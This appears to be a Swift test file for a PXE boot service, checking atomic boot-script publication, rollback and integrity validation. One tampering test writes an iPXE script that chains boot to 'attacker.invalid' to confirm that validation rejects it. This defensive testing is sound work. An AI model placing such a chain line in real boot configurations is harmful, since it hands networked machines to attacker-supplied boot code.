import CryptoKit
import Darwin
import Foundation
import PXECore
import Testing
@testable import PXEServiceKit

@Suite("Atomic boot publication", .serialized)
struct BootPublicationTests {
    @Test("complete immutable generations switch atomically and revoke removed routes")
    func completeGenerationSwitch() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let firstImage = try fixture.makeReadyImage(name: "First")
        let secondImage = try fixture.makeReadyImage(name: "Second")
        let publisher = BootScriptPublisher(libraryRoot: fixture.root)

        let first = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [firstImage, secondImage]),
            serverAddress: "192.0.2.10",
            httpPort: 8080
        )
        #expect(first.catalogRevision == 1)
        #expect(first.previousGenerationID == nil)
        try assertSealedGeneration(first)

        let firstMenu = try String(
            contentsOf: first.generationURL.appendingPathComponent("menu.ipxe"),
            encoding: .utf8
        )
        #expect(firstMenu.contains(firstImage.id.uuidString.lowercased()))
        #expect(firstMenu.contains(secondImage.id.uuidString.lowercased()))
        let firstMenuDigest = try publicationDigest(first.generationURL.appendingPathComponent("menu.ipxe"))

        let second = try await publisher.publish(
            catalog: ImageCatalog(revision: 2, images: [secondImage]),
            serverAddress: "192.0.2.10",
            httpPort: 8080
        )
        #expect(second.generationID != first.generationID)
        #expect(second.previousGenerationID == first.generationID)
        #expect(try activeGenerationID(in: fixture.root) == second.generationID)
        #expect(try previousGenerationID(in: fixture.root) == first.generationID)
        #expect(try publicationDigest(first.generationURL.appendingPathComponent("menu.ipxe")) == firstMenuDigest)
        try assertSealedGeneration(second)

        let secondMenu = try String(
            contentsOf: second.generationURL.appendingPathComponent("menu.ipxe"),
            encoding: .utf8
        )
        #expect(!secondMenu.contains(firstImage.id.uuidString.lowercased()))
        #expect(secondMenu.contains(secondImage.id.uuidString.lowercased()))

        let router = try HTTPAssetRouter(contentRoot: fixture.root)
        #expect(
            try router.route(uri: "/boot/menu.ipxe")
                == .file(second.generationURL.appendingPathComponent("menu.ipxe"))
        )
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/boot/image/\(firstImage.id.uuidString).ipxe")
        }
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/assets/\(firstImage.id.uuidString)/source.iso")
        }
        #expect(
            try router.route(uri: "/boot/image/\(secondImage.id.uuidString).ipxe")
                == .file(second.generationURL.appendingPathComponent("Images/\(secondImage.id.uuidString).ipxe"))
        )
        #expect(
            try router.route(uri: "/assets/\(secondImage.id.uuidString)/source.iso")
                == .file(fixture.root.appendingPathComponent("Images/\(secondImage.id.uuidString).iso"))
        )

        var demotedImage = secondImage
        demotedImage.state = .actionRequired
        let empty = try await publisher.publish(
            catalog: ImageCatalog(revision: 3, images: [demotedImage]),
            serverAddress: "192.0.2.10",
            httpPort: 8080
        )
        #expect(empty.previousGenerationID == second.generationID)
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/boot/image/\(secondImage.id.uuidString).ipxe")
        }
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/assets/\(secondImage.id.uuidString)/source.iso")
        }
        let retained = try generationIDs(in: fixture.root)
        #expect(retained == Set([second.generationID, empty.generationID]))
    }

    @Test("every injected publication failure preserves the active bootable generation")
    func injectedFailuresRollback() async throws {
        for faultPoint in BootPublicationFaultPoint.allCases {
            let fixture = try PublicationFixture()
            defer { try? FileManager.default.removeItem(at: fixture.root) }
            let stableImage = try fixture.makeReadyImage(name: "Stable")
            let replacementImage = try fixture.makeReadyImage(name: "Replacement")
            let stablePublisher = BootScriptPublisher(libraryRoot: fixture.root)
            let stable = try await stablePublisher.publish(
                catalog: ImageCatalog(revision: 1, images: [stableImage]),
                serverAddress: "192.0.2.20",
                httpPort: 8080
            )
            let stableMenuDigest = try publicationDigest(
                stable.generationURL.appendingPathComponent("menu.ipxe")
            )
            let failingPublisher = BootScriptPublisher(
                libraryRoot: fixture.root,
                faultInjector: { point, _ in
                    if point == faultPoint { throw InjectedPublicationFailure() }
                }
            )

            await #expect(throws: InjectedPublicationFailure.self) {
                try await failingPublisher.publish(
                    catalog: ImageCatalog(revision: 2, images: [replacementImage]),
                    serverAddress: "192.0.2.20",
                    httpPort: 8080
                )
            }

            #expect(try activeGenerationID(in: fixture.root) == stable.generationID)
            #expect(try publicationDigest(stable.generationURL.appendingPathComponent("menu.ipxe")) == stableMenuDigest)
            #expect(try generationIDs(in: fixture.root) == Set([stable.generationID]))
            let router = try HTTPAssetRouter(contentRoot: fixture.root)
            #expect(
                try router.route(uri: "/boot/image/\(stableImage.id.uuidString).ipxe")
                    == .file(stable.generationURL.appendingPathComponent("Images/\(stableImage.id.uuidString).ipxe"))
            )
            #expect(throws: ServiceError.self) {
                try router.route(uri: "/boot/image/\(replacementImage.id.uuidString).ipxe")
            }
            #expect(try previousGenerationID(in: fixture.root) == nil)
        }
    }

    @Test("validation rejects corrupted scripts, unsafe permissions, and changed assets before activation")
    func validationFailuresNeverActivate() async throws {
        for (index, corruption) in PublicationCorruption.allCases.enumerated() {
            let fixture = try PublicationFixture()
            defer { try? FileManager.default.removeItem(at: fixture.root) }
            let stableImage = try fixture.makeReadyImage(name: "Stable-\(index)")
            let candidateImage = try fixture.makeReadyImage(name: "Candidate-\(index)")
            let stable = try await BootScriptPublisher(libraryRoot: fixture.root).publish(
                catalog: ImageCatalog(revision: 1, images: [stableImage]),
                serverAddress: "192.0.2.30",
                httpPort: 8080
            )
            let publisher = BootScriptPublisher(
                libraryRoot: fixture.root,
                faultInjector: { point, generation in
                    switch corruption {
                    case .script where point == .afterStaging:
                        try Data("#!ipxe\nchain http://attacker.invalid/boot.ipxe\n".utf8)
                            .write(to: generation.appendingPathComponent(
                                "Images/\(candidateImage.id.uuidString).ipxe"
                            ))
                    case .permissions where point == .beforeValidation:
                        guard chmod(
                            generation.appendingPathComponent(
                                "Images/\(candidateImage.id.uuidString).ipxe"
                            ).path,
                            0o644
                        ) == 0 else {
                            throw POSIXError(.init(rawValue: errno) ?? .EIO)
                        }
                    case .asset where point == .afterStaging:
                        try Data("changed-kernel".utf8).write(
                            to: fixture.assetURL(for: candidateImage.id, name: "casper/vmlinuz")
                        )
                    default:
                        break
                    }
                }
            )

            await #expect(throws: ServiceError.self) {
                try await publisher.publish(
                    catalog: ImageCatalog(revision: 2, images: [candidateImage]),
                    serverAddress: "192.0.2.30",
                    httpPort: 8080
                )
            }
            #expect(try activeGenerationID(in: fixture.root) == stable.generationID)
            #expect(try generationIDs(in: fixture.root) == Set([stable.generationID]))
        }
    }

    @Test("runtime HTTP permission enforcement preserves sealed generations and active pointers")
    func runtimePermissionsPreservePublication() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let image = try fixture.makeReadyImage(name: "Runtime")
        let publication = try await BootScriptPublisher(libraryRoot: fixture.root).publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            serverAddress: "192.0.2.35",
            httpPort: 8080
        )

        try HTTPContentPermissionEnforcer.enforce(at: fixture.root)

        try assertSealedGeneration(publication)
        #expect(try activeGenerationID(in: fixture.root) == publication.generationID)
        let router = try HTTPAssetRouter(contentRoot: fixture.root)
        #expect(
            try router.route(uri: "/boot/image/\(image.id.uuidString).ipxe")
                == .file(publication.generationURL.appendingPathComponent(
                    "Images/\(image.id.uuidString).ipxe"
                ))
        )
    }

    @Test("known-good generation can be restored explicitly")
    func explicitRollback() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let firstImage = try fixture.makeReadyImage(name: "First")
        let secondImage = try fixture.makeReadyImage(name: "Second")
        let publisher = BootScriptPublisher(libraryRoot: fixture.root)
        let first = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [firstImage]),
            serverAddress: "192.0.2.40",
            httpPort: 8080
        )
        let second = try await publisher.publish(
            catalog: ImageCatalog(revision: 2, images: [secondImage]),
            serverAddress: "192.0.2.40",
            httpPort: 8080
        )

        let restored = try await publisher.rollbackToPreviousGeneration()
        #expect(restored.generationID == first.generationID)
        #expect(restored.previousGenerationID == second.generationID)
        let router = try HTTPAssetRouter(contentRoot: fixture.root)
        #expect(
            try router.route(uri: "/boot/image/\(firstImage.id.uuidString).ipxe")
                == .file(first.generationURL.appendingPathComponent("Images/\(firstImage.id.uuidString).ipxe"))
        )
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/boot/image/\(secondImage.id.uuidString).ipxe")
        }
    }
}

private struct InjectedPublicationFailure: Error {}

private enum PublicationCorruption: CaseIterable, Sendable {
    case script
    case permissions
    case asset
}

private final class PublicationFixture: @unchecked Sendable {
    let root: URL

    init() throws {
        root = FileManager.default.temporaryDirectory
            .appendingPathComponent("PXEPublicationTests-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
    }

    func makeReadyImage(name: String) throws -> ManagedBootImage {
        let imageID = UUID()
        let isoData = Data("iso-\(name)".utf8)
        let kernelData = Data("kernel-\(name)".utf8)
        let initrdData = Data("initrd-\(name)".utf8)
        let iso = root.appendingPathComponent("Images/\(imageID.uuidString).iso")
        let kernel = assetURL(for: imageID, name: "casper/vmlinuz")
        let initrd = assetURL(for: imageID, name: "casper/initrd")
        try FileManager.default.createDirectory(at: iso.deletingLastPathComponent(), withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: kernel.deletingLastPathComponent(), withIntermediateDirectories: true)
        try isoData.write(to: iso)
        try kernelData.write(to: kernel)
        try initrdData.write(to: initrd)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: iso.path)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: kernel.path)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: initrd.path)
        return ManagedBootImage(
            id: imageID,
            originalFilename: "ubuntu-24.04.2-\(name).iso",
            storedFilename: "\(imageID.uuidString).iso",
            byteCount: Int64(isoData.count),
            sha256: publicationDigest(isoData),
            importedAt: Date(),
            classification: ISOClassification(
                family: .ubuntu,
                displayName: name,
                version: "24.04.2",
                architecture: .x86_64,
                supportedFirmware: [.bios, .uefiX64],
                requiredRelativePaths: ["casper/vmlinuz", "casper/initrd"],
                recipeID: "org.pxestudio.ubuntu.lts",
                kernelArguments: ["ip=dhcp", "boot=casper"]
            ),
            state: .ready,
            sourceIntegrityState: .verified,
            sourceIntegrity: SourceIntegrityRecord(
                byteCount: Int64(isoData.count),
                sha256: publicationDigest(isoData)
            ),
            extractedAssetIntegrityState: .verified,
            extractedAssetIntegrity: [
                ExtractedAssetIntegrityRecord(
                    relativePath: "casper/vmlinuz",
                    byteCount: Int64(kernelData.count),
                    sha256: publicationDigest(kernelData)
                ),
                ExtractedAssetIntegrityRecord(
                    relativePath: "casper/initrd",
                    byteCount: Int64(initrdData.count),
                    sha256: publicationDigest(initrdData)
                ),
            ]
        )
    }

    func assetURL(for imageID: UUID, name: String) -> URL {
        root.appendingPathComponent("Assets/\(imageID.uuidString)/\(name)")
    }
}

private func assertSealedGeneration(_ publication: BootPublication) throws {
    #expect(try publicationMode(publication.generationURL) == 0o555)
    #expect(try publicationMode(publication.generationURL.appendingPathComponent("Images")) == 0o555)
    let manifestURL = publication.generationURL.appendingPathComponent("manifest.json")
    #expect(try publicationMode(manifestURL) == 0o444)
    let manifest = try JSONDecoder().decode(BootGenerationManifest.self, from: Data(contentsOf: manifestURL))
    #expect(manifest.generationID == publication.generationID)
    #expect(manifest.catalogRevision == publication.catalogRevision)
    for script in manifest.scripts {
        let scriptURL = publication.generationURL.appendingPathComponent(script.relativePath)
        #expect(try publicationMode(scriptURL) == 0o444)
        #expect(try publicationDigest(scriptURL) == script.sha256)
        #expect((try Data(contentsOf: scriptURL)).count == script.byteCount)
    }
    for asset in manifest.assets {
        #expect(asset.route.hasPrefix("/assets/"))
        #expect(asset.sha256.count == 64)
        #expect(asset.byteCount > 0)
    }
}

private func activeGenerationID(in root: URL) throws -> UUID? {
    try generationID(forPointer: "Active", in: root)
}

private func previousGenerationID(in root: URL) throws -> UUID? {
    try generationID(forPointer: "Previous", in: root)
}

private func generationID(forPointer name: String, in root: URL) throws -> UUID? {
    let pointer = root.appendingPathComponent("Boot/\(name)")
    guard FileManager.default.fileExists(atPath: pointer.path) else { return nil }
    let destination = try FileManager.default.destinationOfSymbolicLink(atPath: pointer.path)
    return UUID(uuidString: URL(fileURLWithPath: destination).lastPathComponent)
}

private func generationIDs(in root: URL) throws -> Set<UUID> {
    let generations = root.appendingPathComponent("Boot/Generations", isDirectory: true)
    guard FileManager.default.fileExists(atPath: generations.path) else { return [] }
    return Set(try FileManager.default.contentsOfDirectory(atPath: generations.path).compactMap(UUID.init(uuidString:)))
}

private func publicationMode(_ url: URL) throws -> mode_t {
    var metadata = stat()
    guard lstat(url.path, &metadata) == 0 else {
        throw POSIXError(.init(rawValue: errno) ?? .EIO)
    }
    return metadata.st_mode & mode_t(0o7777)
}

private func publicationDigest(_ data: Data) -> String {
    SHA256.hash(data: data).map { String(format: "%02x", $0) }.joined()
}

private func publicationDigest(_ url: URL) throws -> String {
    publicationDigest(try Data(contentsOf: url))
}
